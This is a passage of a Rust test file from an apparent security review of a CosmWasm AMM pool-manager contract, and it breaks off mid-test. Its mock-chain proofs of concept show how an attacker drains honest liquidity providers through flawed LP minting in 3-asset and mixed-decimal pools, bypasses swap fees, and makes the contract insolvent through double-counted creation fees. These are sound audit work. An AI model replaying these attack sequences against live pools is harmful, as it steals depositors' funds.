// Hunt reviewer A: pool-manager proofs (end-to-end through the real ExecuteMsg handlers).
#![allow(clippy::unwrap_used, dead_code)]

use amm::constants::{LP_SYMBOL, MONTH_IN_SECONDS};
use amm::epoch_manager::EpochConfig;
use amm::fee::{Fee, PoolFee};
use amm::pool_manager::{ExecuteMsg, PoolType, QueryMsg, SimulationResponse};
use common_testing::multi_test::stargate_mock::StargateMock;
use cosmwasm_std::testing::MockStorage;
use cosmwasm_std::{coin, Addr, Coin, Decimal, Empty, Timestamp, Uint64};
use cw_multi_test::{
    App, AppBuilder, AppResponse, BankKeeper, Contract, ContractWrapper, DistributionKeeper,
    Executor, FailingModule, GovFailingModule, IbcFailingModule, MockApiBech32, StakeKeeper,
    WasmKeeper,
};

use super::suite::{epoch_manager_contract, farm_manager_contract, fee_collector_contract};

type HApp = App<
    BankKeeper,
    MockApiBech32,
    MockStorage,
    FailingModule<Empty, Empty, Empty>,
    WasmKeeper<Empty, Empty>,
    StakeKeeper,
    DistributionKeeper,
    IbcFailingModule,
    GovFailingModule,
    StargateMock,
>;

fn pm_contract() -> Box<dyn Contract<Empty>> {
    Box::new(
        ContractWrapper::new_with_empty(
            crate::contract::execute,
            crate::contract::instantiate,
            crate::contract::query,
        )
        .with_reply(crate::contract::reply),
    )
}

pub struct H {
    pub app: HApp,
    pub users: Vec<Addr>,
    pub pm: Addr,
    pub fm: Addr,
    pub fc: Addr,
    pub em: Addr,
}

pub fn zero_fees() -> PoolFee {
    PoolFee {
        protocol_fee: Fee {
            share: Decimal::zero(),
        },
        swap_fee: Fee {
            share: Decimal::zero(),
        },
        burn_fee: Fee {
            share: Decimal::zero(),
        },
        extra_fees: vec![],
    }
}

impl H {
    pub fn new(balances: Vec<Coin>) -> H {
        let users: Vec<Addr> = vec![
            Addr::unchecked("mantra15n2dapfyf7mzz70y0srycnduw5skp0s9u9g74e"),
            Addr::unchecked("mantra13cxr0w5tvczvte29r5n0mauejmrg83m4zxj4l2"),
            Addr::unchecked("mantra150qvkpleat9spklzs3mtwdxszjpeyjcssce49d"),
            Addr::unchecked("mantra15dzl255vgd8t4y2jdjkeyrjqjygv446nr58ltm"),
        ];
        let us = users.clone();
        let mut app = AppBuilder::new()
            .with_api(MockApiBech32::new("mantra"))
            .with_wasm(WasmKeeper::default())
            .with_bank(BankKeeper::new())
            .with_stargate(StargateMock::new("uom".to_string(), "8888".to_string()))
            .build(|router, _api, storage| {
                for u in us.iter() {
                    router.bank.init_balance(storage, u, balances.clone()).unwrap();
                }
            });
        let creator = users[0].clone();
        let em_id = app.store_code(epoch_manager_contract());
        let em = app
            .instantiate_contract(
                em_id,
                creator.clone(),
                &amm::epoch_manager::InstantiateMsg {
                    owner: creator.to_string(),
                    epoch_config: EpochConfig {
                        duration: Uint64::new(86_400),
                        genesis_epoch: Uint64::new(1_714_057_200),
                    },
                },
                &[],
                "em",
                None,
            )
            .unwrap();
        let fc_id = app.store_code(fee_collector_contract());
        let fc = app
            .instantiate_contract(
                fc_id,
                creator.clone(),
                &amm::fee_collector::InstantiateMsg {},
                &[],
                "fc",
                None,
            )
            .unwrap();
        let fm_id = app.store_code(farm_manager_contract());
        let fm = app
            .instantiate_contract(
                fm_id,
                creator.clone(),
                &amm::farm_manager::InstantiateMsg {
                    owner: creator.to_string(),
                    epoch_manager_addr: em.to_string(),
                    fee_collector_addr: fc.to_string(),
                    pool_manager_addr: "".to_string(),
                    create_farm_fee: coin(1_000, "uom"),
                    max_concurrent_farms: 5,
                    max_farm_epoch_buffer: 14,
                    min_unlocking_duration: 86_400,
                    max_unlocking_duration: 31_536_000,
                    farm_expiration_time: MONTH_IN_SECONDS,
                    emergency_unlock_penalty: Decimal::percent(10),
                },
                &[],
                "fm",
                None,
            )
            .unwrap();
        let mut block = app.block_info();
        block.time = Timestamp::from_seconds(1_714_057_200 + 86_400);
        app.set_block(block);
        let pm_id = app.store_code(pm_contract());
        let pm = app
            .instantiate_contract(
                pm_id,
                creator.clone(),
                &amm::pool_manager::InstantiateMsg {
                    fee_collector_addr: fc.to_string(),
                    farm_manager_addr: fm.to_string(),
                    pool_creation_fee: coin(1_000, "uusd"),
                },
                &[],
                "pm",
                Some(creator.to_string()),
            )
            .unwrap();
        app.execute_contract(
            creator.clone(),
            fm.clone(),
            &amm::farm_manager::ExecuteMsg::UpdateConfig {
                fee_collector_addr: None,
                epoch_manager_addr: None,
                pool_manager_addr: Some(pm.to_string()),
                create_farm_fee: None,
                max_concurrent_farms: None,
                max_farm_epoch_buffer: None,
                min_unlocking_duration: None,
                max_unlocking_duration: None,
                farm_expiration_time: None,
                emergency_unlock_penalty: None,
            },
            &[],
        )
        .unwrap();
        H {
            app,
            users,
            pm,
            fm,
            fc,
            em,
        }
    }

    pub fn lp(&self, id: &str) -> String {
        format!("factory/{}/{}.{}", self.pm, id, LP_SYMBOL)
    }

    pub fn create_pool(
        &mut self,
        who: usize,
        denoms: &[&str],
        decimals: Vec<u8>,
        fees: PoolFee,
        pool_type: PoolType,
        id: &str,
    ) -> String {
        let sender = self.users[who].clone();
        self.app
            .execute_contract(
                sender,
                self.pm.clone(),
                &ExecuteMsg::CreatePool {
                    asset_denoms: denoms.iter().map(|d| d.to_string()).collect(),
                    asset_decimals: decimals,
                    pool_fees: fees,
                    pool_type,
                    pool_identifier: Some(id.to_string()),
                },
                &[coin(1000, "uusd"), coin(8888, "uom")],
            )
            .unwrap();
        format!("o.{id}")
    }

    #[allow(clippy::too_many_arguments)]
    pub fn provide(
        &mut self,
        who: usize,
        pool: &str,
        funds: Vec<Coin>,
        slippage: Option<Decimal>,
        unlocking: Option<u64>,
        lock_id: Option<String>,
    ) -> anyhow::Result<AppResponse> {
        let mut funds = funds;
        funds.sort_by(|a, b| a.denom.cmp(&b.denom));
        let sender = self.users[who].clone();
        self.app.execute_contract(
            sender,
            self.pm.clone(),
            &ExecuteMsg::ProvideLiquidity {
                slippage_tolerance: slippage,
                max_spread: Some(Decimal::percent(50)),
                receiver: None,
                pool_identifier: pool.to_string(),
                unlocking_duration: unlocking,
                lock_position_identifier: lock_id,
            },
            &funds,
        )
    }

    pub fn withdraw_all(&mut self, who: usize, pool: &str) -> anyhow::Result<AppResponse> {
        let lp = self.lp(pool);
        let bal = self.bal(who, &lp);
        let sender = self.users[who].clone();
        self.app.execute_contract(
            sender,
            self.pm.clone(),
            &ExecuteMsg::WithdrawLiquidity {
                pool_identifier: pool.to_string(),
            },
            &[coin(bal, lp)],
        )
    }

    pub fn swap(
        &mut self,
        who: usize,
        pool: &str,
        offer: Coin,
        ask: &str,
    ) -> anyhow::Result<AppResponse> {
        let sender = self.users[who].clone();
        self.app.execute_contract(
            sender,
            self.pm.clone(),
            &ExecuteMsg::Swap {
                ask_asset_denom: ask.to_string(),
                belief_price: None,
                max_spread: Some(Decimal::percent(50)),
                receiver: None,
                pool_identifier: pool.to_string(),
            },
            &[offer],
        )
    }

    pub fn simulate(&self, pool: &str, offer: Coin, ask: &str) -> SimulationResponse {
        self.app
            .wrap()
            .query_wasm_smart(
                &self.pm,
                &QueryMsg::Simulation {
                    offer_asset: offer,
                    ask_asset_denom: ask.to_string(),
                    pool_identifier: pool.to_string(),
                },
            )
            .unwrap()
    }

    pub fn bal(&self, who: usize, denom: &str) -> u128 {
        self.app
            .wrap()
            .query_balance(&self.users[who], denom)
            .unwrap()
            .amount
            .u128()
    }

    pub fn bal_addr(&self, a: &Addr, denom: &str) -> u128 {
        self.app.wrap().query_balance(a, denom).unwrap().amount.u128()
    }
}

pub fn big_balances() -> Vec<Coin> {
    vec![
        coin(1_000_000_000_000_000_000_000_000u128, "uwhale"),
        coin(1_000_000_000_000_000_000_000_000u128, "uluna"),
        coin(1_000_000_000_000_000_000_000_000u128, "uosmo"),
        coin(1_000_000_000_000_000_000_000_000u128, "adai"),
        coin(1_000_000_000_000_000_000_000_000u128, "uusdc"),
        coin(1_000_000_000u128, "uusd"),
        coin(1_000_000_000u128, "uom"),
    ]
}

/// A-03: a ConstantProduct pool can be created with 3 or 4 assets, but the LP share is computed
/// from deposits[0] and deposits[1] only (liquidity/commands.rs:188-189 and :230). An attacker
/// deposits 2 of the 3 assets, receives a full share, and withdraws a pro-rata part of the
/// third asset which they never deposited.
#[test]
fn hunt_a03_constant_product_3_asset_pool_third_asset_stolen() {
    let mut h = H::new(big_balances());
    let pool = h.create_pool(
        0,
        &["uwhale", "uluna", "uosmo"],
        vec![6, 6, 6],
        zero_fees(),
        PoolType::ConstantProduct,
        "three",
    );
    let one_m = 1_000_000u128;
    // honest LP deposits all three assets
    h.provide(
        1,
        &pool,
        vec![
            coin(one_m, "uwhale"),
            coin(one_m, "uluna"),
            coin(one_m, "uosmo"),
        ],
        None,
        None,
        None,
    )
    .unwrap();

    let attacker = 2usize;
    let w0 = h.bal(attacker, "uwhale");
    let l0 = h.bal(attacker, "uluna");
    let o0 = h.bal(attacker, "uosmo");
    // attacker deposits only uluna + uosmo (the two denoms that sort first)
    h.provide(
        attacker,
        &pool,
        vec![coin(one_m, "uluna"), coin(one_m, "uosmo")],
        None,
        None,
        None,
    )
    .unwrap();
    h.withdraw_all(attacker, &pool).unwrap();
    let w1 = h.bal(attacker, "uwhale");
    let l1 = h.bal(attacker, "uluna");
    let o1 = h.bal(attacker, "uosmo");
    println!(
        "attacker deltas whale +{} luna -{} osmo -{}",
        w1 - w0,
        l0 - l1,
        o0 - o1
    );
    // attacker gets ~half of the honest LP's uwhale for free and loses (almost) nothing
    assert!(w1 - w0 >= 499_000);
    assert!(l0 - l1 <= 1);
    assert!(o0 - o1 <= 1);

    // honest LP withdraws and has lost ~half of their uwhale
    let hw0 = h.bal(1, "uwhale");
    h.withdraw_all(1, &pool).unwrap();
    let hw1 = h.bal(1, "uwhale");
    assert!(hw1 - hw0 < 501_000);
}


/// A-04: StableSwap LP minting (compute_d / compute_lp_mint_amount_for_stableswap_deposit,
/// helpers.rs:710 and :790, called from liquidity/commands.rs:237 and :257) runs the invariant on RAW
/// amounts and ignores pool.asset_decimals, while swaps normalise decimals. In a 6-dec/18-dec
/// stable pool (USDC/DAI) the curve sees a 1:1e12 imbalanced pool, so an imbalanced deposit of
/// the 18-dec asset mints far too many LP tokens. Deposit + withdraw drains the honest LP.
#[test]
fn hunt_a04_stableswap_lp_mint_ignores_decimals_drains_pool() {
    let mut h = H::new(big_balances());
    let t = 1_000_000_000_000u128; // 1M USDC (6 dec)
    let pd = h.create_pool(0, &["uusdc", "adai"], vec![6, 18], zero_fees(), PoolType::StableSwap { amp: 100 }, "usdcdai");
    // honest LP: 1M USDC + 1M DAI
    h.provide(1, &pd, vec![coin(t, "uusdc"), coin(t * 1_000_000_000_000, "adai")], None, None, None).unwrap();

    let a = 2usize;
    let u0 = h.bal(a, "uusdc");
    let d0 = h.bal(a, "adai");
    // attacker: 500k DAI + 1 micro USDC (two assets => not the single-sided path)
    h.provide(a, &pd, vec![coin(1, "uusdc"), coin(500_000u128 * 1_000_000_000_000_000_000, "adai")], None, None, None).unwrap();
    h.withdraw_all(a, &pd).unwrap();
    let du = h.bal(a, "uusdc") as i128 - u0 as i128;
    let dd = h.bal(a, "adai") as i128 - d0 as i128;
    // value in whole dollars: 1 USDC = 1e6, 1 DAI = 1e18
    let profit_usd = du / 1_000_000 + dd / 1_000_000_000_000_000_000;
    println!("attacker usdc {du} dai {dd} profit ${profit_usd}");
    assert!(profit_usd > 90_000, "attacker profit {profit_usd}");

    // honest LP withdraws: lost > $90k of the $2M deposited
    let hu0 = h.bal(1, "uusdc");
    let hd0 = h.bal(1, "adai");
    h.withdraw_all(1, &pd).unwrap();
    let hu = (h.bal(1, "uusdc") - hu0) as i128 / 1_000_000;
    let hd = (h.bal(1, "adai") - hd0) as i128 / 1_000_000_000_000_000_000;
    println!("honest LP gets back ${}", hu + hd);
    assert!(hu + hd < 1_910_000);

    // control: the same imbalanced deposit in a 6/6-decimal stable pool is NOT profitable
    let p6 = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::StableSwap { amp: 100 }, "ctl");
    h.provide(1, &p6, vec![coin(t, "uwhale"), coin(t, "uluna")], None, None, None).unwrap();
    let w0 = h.bal(a, "uwhale");
    let l0 = h.bal(a, "uluna");
    h.provide(a, &p6, vec![coin(1, "uluna"), coin(500_000_000_000, "uwhale")], None, None, None).unwrap();
    h.withdraw_all(a, &p6).unwrap();
    let net = (h.bal(a, "uwhale") as i128 - w0 as i128) + (h.bal(a, "uluna") as i128 - l0 as i128);
    println!("control net {net}");
    assert!(net <= 0);
}

/// A-05: StableSwap swaps in 3- and 4-asset pools compute D from the offer and ask balances only
/// (helpers.rs:53 `[offer_pool, ask_pool]`, with n_coins = assets.len()). The third balance is
/// ignored, so the swap curve is not the invariant used for LP minting (compute_d over all assets).
#[test]
fn hunt_a05_stableswap_3_asset_swap_ignores_third_balance() {
    let mut h = H::new(big_balances());
    let t = 1_000_000_000_000u128;
    let px = h.create_pool(0, &["uwhale", "uluna", "uosmo"], vec![6, 6, 6], zero_fees(), PoolType::StableSwap { amp: 10 }, "x3");
    h.provide(1, &px, vec![coin(t, "uwhale"), coin(t, "uluna"), coin(t, "uosmo")], None, None, None).unwrap();
    let py = h.create_pool(0, &["uwhale", "uluna", "uosmo"], vec![6, 6, 6], zero_fees(), PoolType::StableSwap { amp: 10 }, "y3");
    h.provide(1, &py, vec![coin(t, "uwhale"), coin(t, "uluna"), coin(1_000_000, "uosmo")], None, None, None).unwrap();
    let sx = h.simulate(&px, coin(300_000_000_000, "uwhale"), "uluna");
    let sy = h.simulate(&py, coin(300_000_000_000, "uwhale"), "uluna");
    println!("x {} y {}", sx.return_amount, sy.return_amount);
    // the uosmo balance (1e12 vs 1e6) has no effect at all on the whale->luna price
    assert_eq!(sx.return_amount, sy.return_amount);
    // while the LP invariant does see it: same whale+luna deposit mints different relative shares
    let ix = h.app.wrap().query_supply(h.lp(&px)).unwrap().amount;
    let iy = h.app.wrap().query_supply(h.lp(&py)).unwrap().amount;
    assert_ne!(ix, iy);
}

fn fee_pct(swap: u64) -> PoolFee {
    let mut f = zero_fees();
    f.swap_fee = Fee {
        share: Decimal::percent(swap),
    };
    f
}

/// A-06: StableSwap deposits are not charged any fee on the imbalanced part (unlike Curve), so
/// deposit-imbalanced + withdraw-proportional is a swap that skips the pool's swap fee.
#[test]
fn hunt_a06_stableswap_imbalanced_deposit_bypasses_swap_fee() {
    let mut h = H::new(big_balances());
    let t = 1_000_000_000_000u128;
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], fee_pct(5), PoolType::StableSwap { amp: 100 }, "fee5");
    h.provide(1, &p, vec![coin(t, "uwhale"), coin(t, "uluna")], None, None, None).unwrap();
    let a = 2usize;
    let w0 = h.bal(a, "uwhale");
    let l0 = h.bal(a, "uluna");
    h.provide(a, &p, vec![coin(1, "uluna"), coin(200_000_000_000, "uwhale")], None, None, None).unwrap();
    h.withdraw_all(a, &p).unwrap();
    let whale_spent = w0 - h.bal(a, "uwhale");
    let luna_got = h.bal(a, "uluna") - l0;
    let direct = h.simulate(&p, coin(whale_spent, "uwhale"), "uluna");
    println!("lp route: spent {whale_spent} whale got {luna_got} luna; direct swap would give {}", direct.return_amount);
    // the LP route gives (much) more than the fee-paying swap for the same whale spent
    assert!(luna_got > direct.return_amount.u128());
    assert!(luna_got - direct.return_amount.u128() > whale_spent / 25); // > 4% of size saved
}

/// A-07: Single-sided liquidity with an unlocking_duration can never succeed: the reply
/// re-enters ProvideLiquidity with info.sender = pool manager and receiver = user, and the
/// check `receiver == info.sender` (liquidity/commands.rs:283-286) always fails.
#[test]
fn hunt_a07_single_side_provision_with_lock_always_fails() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "ss");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    // single-sided without lock works
    h.provide(2, &p, vec![coin(1_000_000, "uwhale")], None, None, None).unwrap();
    // single-sided with lock (the advertised "provide and farm" flow) always reverts
    let r = h.provide(2, &p, vec![coin(1_000_000, "uwhale")], None, Some(86_400), None);
    let e = format!("{:?}", r.unwrap_err());
    println!("{e}");
    assert!(e.contains("Unauthorized"));
    // two-sided with lock works for the same user
    h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, Some(86_400), None).unwrap();
}

/// A-08: lock_position_identifier lookup uses the raw identifier (liquidity/commands.rs:301)
/// while the farm manager stores it as "u-<id>". A second ProvideLiquidity with the same
/// lock_position_identifier never expands the position, it tries to create "u-<id>" again and reverts.
#[test]
fn hunt_a08_lock_position_identifier_prefix_mismatch() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "lk");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, Some(86_400), Some("mine".to_string())).unwrap();
    let r = h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, Some(86_400), Some("mine".to_string()));
    let e = format!("{:?}", r.unwrap_err());
    println!("{e}");
    assert!(e.contains("already exists") || e.contains("PositionAlreadyExists"));
}

/// A-09: StableSwap slippage check is inverted (helpers.rs:437): it reverts when the depositor gets
/// MORE LP per token than the pool average, and never when they get fewer.
#[test]
fn hunt_a09_stableswap_slippage_check_inverted() {
    let mut h = H::new(big_balances());
    let t = 1_000_000_000_000u128;
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::StableSwap { amp: 1 }, "slip");
    h.provide(1, &p, vec![coin(t, "uwhale"), coin(t, "uluna")], None, None, None).unwrap();
    let a = 2usize;
    let w0 = h.bal(a, "uwhale");
    let l0 = h.bal(a, "uluna");
    // very imbalanced deposit with a 0.1% slippage tolerance is accepted...
    h.provide(a, &p, vec![coin(1, "uluna"), coin(3 * t, "uwhale")], Some(Decimal::permille(1)), None, None).unwrap();
    h.withdraw_all(a, &p).unwrap();
    let spent = (w0 + l0) as i128 - (h.bal(a, "uwhale") + h.bal(a, "uluna")) as i128;
    println!("value lost by depositor (1:1 stable): {spent} of {}", 3 * t);
    // ... although the depositor loses far more than 0.1% of the deposit
    assert!(spent > (3 * t / 1000) as i128);
}

/// A-S14: first deposit with any slippage_tolerance reverts (Decimal256::from_ratio(x, 0) panics).
#[test]
fn hunt_as14_first_deposit_with_slippage_tolerance_reverts() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "first");
    // on chain a contract panic aborts the tx; in cw-multi-test it unwinds, so catch it
    let reverted = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        h.provide(1, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], Some(Decimal::percent(1)), None, None).is_err()
    }))
    .unwrap_or(true);
    assert!(reverted);
    h.provide(1, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, None, None).unwrap();
}

// ---------------------------------------------------------------------------------------------
// A-10: minimal faithful model of the token factory with a multi-coin denom creation fee.
// Modelled behaviour (osmosis-std-0.26.0/src/types/osmosis/tokenfactory/v1beta1.rs:36-38):
//   "DenomCreationFee defines the fee to be charged on the creation of a new denom. The fee is
//    drawn from the MsgCreateDenom's sender account, and transferred to the community pool."
// i.e. the whole `denom_creation_fee` Coins list is drawn from the sender (the pool manager).
// Mint/Burn are delegated to the repo's StargateMock unchanged.
mod multi_fee {
    use super::*;
    use cosmwasm_std::{
        to_json_binary, AnyMsg, Api, BankMsg, Binary, BlockInfo, CustomMsg, CustomQuery, Querier,
        Storage,
    };
    use cw_multi_test::{CosmosRouter, Stargate};
    use osmosis_std::types::osmosis::tokenfactory::v1beta1::{Params, QueryParamsResponse};
    use serde::de::DeserializeOwned;

    pub struct MultiFeeTf {
        pub inner: StargateMock,
        pub fees: std::sync::Arc<std::sync::Mutex<Vec<Coin>>>,
    }

    impl Stargate for MultiFeeTf {
        fn execute_any<ExecC, QueryC>(
            &self,
            api: &dyn Api,
            storage: &mut dyn Storage,
            router: &dyn CosmosRouter<ExecC = ExecC, QueryC = QueryC>,
            block: &BlockInfo,
            sender: Addr,
            msg: AnyMsg,
        ) -> anyhow::Result<AppResponse>
        where
            ExecC: CustomMsg + DeserializeOwned + 'static,
            QueryC: CustomQuery + DeserializeOwned + 'static,
        {
            if msg.type_url == "/osmosis.tokenfactory.v1beta1.MsgCreateDenom" {
                // draw the full fee list from the sender
                router.execute(
                    api,
                    storage,
                    block,
                    sender.clone(),
                    BankMsg::Burn {
                        amount: self.fees.lock().unwrap().clone(),
                    }
                    .into(),
                )?;
                return Ok(AppResponse::default());
            }
            self.inner
                .execute_any(api, storage, router, block, sender, msg)
        }

        fn query_stargate(
            &self,
            _api: &dyn Api,
            _storage: &dyn Storage,
            _querier: &dyn Querier,
            _block: &BlockInfo,
            _path: String,
            _data: Binary,
        ) -> anyhow::Result<Binary> {
            Ok(to_json_binary(&QueryParamsResponse {
                params: Some(Params {
                    denom_creation_fee: self
                        .fees
                        .lock()
                        .unwrap()
                        .iter()
                        .map(|c| osmosis_std::types::cosmos::base::v1beta1::Coin {
                            denom: c.denom.clone(),
                            amount: c.amount.to_string(),
                        })
                        .collect(),
                    denom_creation_gas_consume: 0,
                }),
            })?)
        }
    }
}

type MApp = App<
    BankKeeper,
    MockApiBech32,
    MockStorage,
    FailingModule<Empty, Empty, Empty>,
    WasmKeeper<Empty, Empty>,
    StakeKeeper,
    DistributionKeeper,
    IbcFailingModule,
    GovFailingModule,
    multi_fee::MultiFeeTf,
>;

/// A-10: validate_fees_are_paid (helpers.rs:559-597): when the pool-creation-fee denom is one of
/// several token-factory fee coins, the same coins are counted both as the pool creation fee and
/// as the token factory fee. The creator pays only the pool creation fee; the token factory fee
/// is drawn from the pool manager balance, i.e. from LPs' pooled funds.
#[test]
fn hunt_a10_pool_creation_tf_fee_paid_from_lp_funds() {
    let users: Vec<Addr> = vec![
        Addr::unchecked("mantra15n2dapfyf7mzz70y0srycnduw5skp0s9u9g74e"),
        Addr::unchecked("mantra13cxr0w5tvczvte29r5n0mauejmrg83m4zxj4l2"),
        Addr::unchecked("mantra150qvkpleat9spklzs3mtwdxszjpeyjcssce49d"),
    ];
    let us = users.clone();
    // chain token factory fee: starts as a single coin (uom), later governance sets two coins
    let fees = std::sync::Arc::new(std::sync::Mutex::new(vec![coin(1_000, "uom")]));
    let mut app: MApp = AppBuilder::new()
        .with_api(MockApiBech32::new("mantra"))
        .with_wasm(WasmKeeper::default())
        .with_bank(BankKeeper::new())
        .with_stargate(multi_fee::MultiFeeTf {
            inner: StargateMock::new("uom".to_string(), "0".to_string()),
            fees: fees.clone(),
        })
        .build(|router, _api, storage| {
            for u in us.iter() {
                router
                    .bank
                    .init_balance(
                        storage,
                        u,
                        vec![coin(1_000_000_000, "uom"), coin(1_000_000_000, "uusd")],
                    )
                    .unwrap();
            }
        });
    let pm_id = app.store_code(pm_contract());
    let fee_collector = users[0].clone();
    let pm = app
        .instantiate_contract(
            pm_id,
            users[0].clone(),
            &amm::pool_manager::InstantiateMsg {
                fee_collector_addr: fee_collector.to_string(),
                farm_manager_addr: users[0].to_string(),
                pool_creation_fee: coin(1_000, "uusd"),
            },
            &[],
            "pm",
            None,
        )
        .unwrap();
    let create = |app: &mut MApp, who: &Addr, id: &str, funds: Vec<Coin>| {
        app.execute_contract(
            who.clone(),
            pm.clone(),
            &ExecuteMsg::CreatePool {
                asset_denoms: vec!["uom".to_string(), "uusd".to_string()],
                asset_decimals: vec![6, 6],
                pool_fees: zero_fees(),
                pool_type: PoolType::ConstantProduct,
                pool_identifier: Some(id.to_string()),
            },
            &funds,
        )
    };
    // honest creator pays the full fee (pool fee + tf fee) and an LP deposits
    create(&mut app, &users[1], "honest", vec![coin(1_000, "uom"), coin(1_000, "uusd")]).unwrap();
    app.execute_contract(
        users[1].clone(),
        pm.clone(),
        &ExecuteMsg::ProvideLiquidity {
            slippage_tolerance: None,
            max_spread: None,
            receiver: None,
            pool_identifier: "o.honest".to_string(),
            unlocking_duration: None,
            lock_position_identifier: None,
        },
        &[coin(1_000_000, "uom"), coin(1_000_000, "uusd")],
    )
    .unwrap();
    let bal = |app: &MApp, d: &str| app.wrap().query_balance(&pm, d).unwrap().amount.u128();
    assert_eq!(bal(&app, "uom"), 1_000_000);
    assert_eq!(bal(&app, "uusd"), 1_000_000);

    // token factory params now charge 1_000 uom + 1_000 uusd per denom
    *fees.lock().unwrap() = vec![coin(1_000, "uom"), coin(1_000, "uusd")];
    // attacker pays ONLY 1_000 uusd (the pool creation fee) and creates 5 pools
    let attacker = users[2].clone();
    for i in 0..5 {
        create(&mut app, &attacker, &format!("atk{i}"), vec![coin(1_000, "uusd")]).unwrap();
    }
    // the token factory fee of every pool was paid out of the LP's pooled funds
    println!("pm balances uom {} uusd {}", bal(&app, "uom"), bal(&app, "uusd"));
    assert_eq!(bal(&app, "uom"), 1_000_000 - 5 * 1_000);
    assert_eq!(bal(&app, "uusd"), 1_000_000 - 5 * 1_000);
    // the pool ledger still says 1_000_000 / 1_000_000: the LP cannot withdraw everything
    let lp = format!("factory/{}/o.honest.LP", pm);
    let lp_bal = app.wrap().query_balance(&users[1], &lp).unwrap().amount;
    let r = app.execute_contract(
        users[1].clone(),
        pm.clone(),
        &ExecuteMsg::WithdrawLiquidity {
            pool_identifier: "o.honest".to_string(),
        },
        &[coin(lp_bal.u128(), lp)],
    );
    assert!(r.is_err(), "withdraw should fail: contract is insolvent");
}

/// A-S15: swap with a belief_price reverts for any offer above ~3.4e20 units (≈340 tokens of an
/// 18-decimal asset): assert_max_spread uses Decimal::from_ratio(offer_amount, 1)
/// (swap/perform_swap.rs:151).
#[test]
fn hunt_as15_swap_with_belief_price_overflows_for_18_decimal_amounts() {
    let mut h = H::new(big_balances());
    let e18 = 1_000_000_000_000_000_000u128;
    let p = h.create_pool(0, &["adai", "uluna"], vec![18, 18], zero_fees(), PoolType::ConstantProduct, "big");
    h.provide(1, &p, vec![coin(1_000_000 * e18, "adai"), coin(1_000_000 * e18, "uluna")], None, None, None).unwrap();
    let sender = h.users[2].clone();
    let pm = h.pm.clone();
    let reverted = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        h.app
            .execute_contract(
                sender.clone(),
                pm.clone(),
                &ExecuteMsg::Swap {
                    ask_asset_denom: "uluna".to_string(),
                    belief_price: Some(Decimal::one()),
                    max_spread: Some(Decimal::percent(5)),
                    receiver: None,
                    pool_identifier: p.clone(),
                },
                &[coin(1_000 * e18, "adai")],
            )
            .is_err()
    }))
    .unwrap_or(true);
    assert!(reverted);
    // same swap without belief_price works
    h.swap(2, &p, coin(1_000 * e18, "adai"), "uluna").unwrap();
}

/// A-S16: a StableSwap pool whose first deposit omits one asset can never take a second deposit:
/// compute_d divides by the zero balance (helpers.rs:736 unwrap on checked_div).
#[test]
fn hunt_as16_stableswap_partial_first_deposit_bricks_deposits() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uwhale", "uluna", "uosmo"], vec![6, 6, 6], zero_fees(), PoolType::StableSwap { amp: 100 }, "part");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    let reverted = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna"), coin(1_000_000, "uosmo")], None, None, None).is_err()
    }))
    .unwrap_or(true);
    assert!(reverted);
}

/// A-S17: single-sided provision swaps exactly half and deposits min-share, the excess offer
/// asset is donated to the pool (no optimal-swap formula, no refund).
#[test]
fn hunt_as17_single_side_provision_loses_value() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "zap");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    let a = 2usize;
    let direct = h.simulate(&p, coin(200_000_000, "uwhale"), "uluna").return_amount.u128();
    let w0 = h.bal(a, "uwhale");
    let l0 = h.bal(a, "uluna");
    h.provide(a, &p, vec![coin(400_000_000, "uwhale")], None, None, None).unwrap();
    h.withdraw_all(a, &p).unwrap();
    let dw = w0 as i128 - h.bal(a, "uwhale") as i128;
    let dl = h.bal(a, "uluna") as i128 - l0 as i128;
    println!("zap: spent {dw} whale, got back {dl} luna");
    // a plain swap of the same 200M whale would have returned `direct` luna; the zap returns
    // > 20M (5% of the 400M deposit) less
    println!("direct swap would give {direct}");
    assert!(dw <= 200_000_001);
    assert!(direct as i128 - dl > 20_000_000);
}

/// A-S22: StableSwap reverse simulation ignores extra_fees (queries.rs:121-128): swapping the
/// quoted offer amount returns less than the requested ask amount.
#[test]
fn hunt_as22_stable_reverse_simulation_ignores_extra_fees() {
    let mut h = H::new(big_balances());
    let mut fees = zero_fees();
    fees.extra_fees = vec![Fee {
        share: Decimal::percent(10),
    }];
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], fees, PoolType::StableSwap { amp: 100 }, "rev");
    h.provide(1, &p, vec![coin(1_000_000_000_000, "uwhale"), coin(1_000_000_000_000, "uluna")], None, None, None).unwrap();
    let rev: amm::pool_manager::ReverseSimulationResponse = h
        .app
        .wrap()
        .query_wasm_smart(
            &h.pm,
            &QueryMsg::ReverseSimulation {
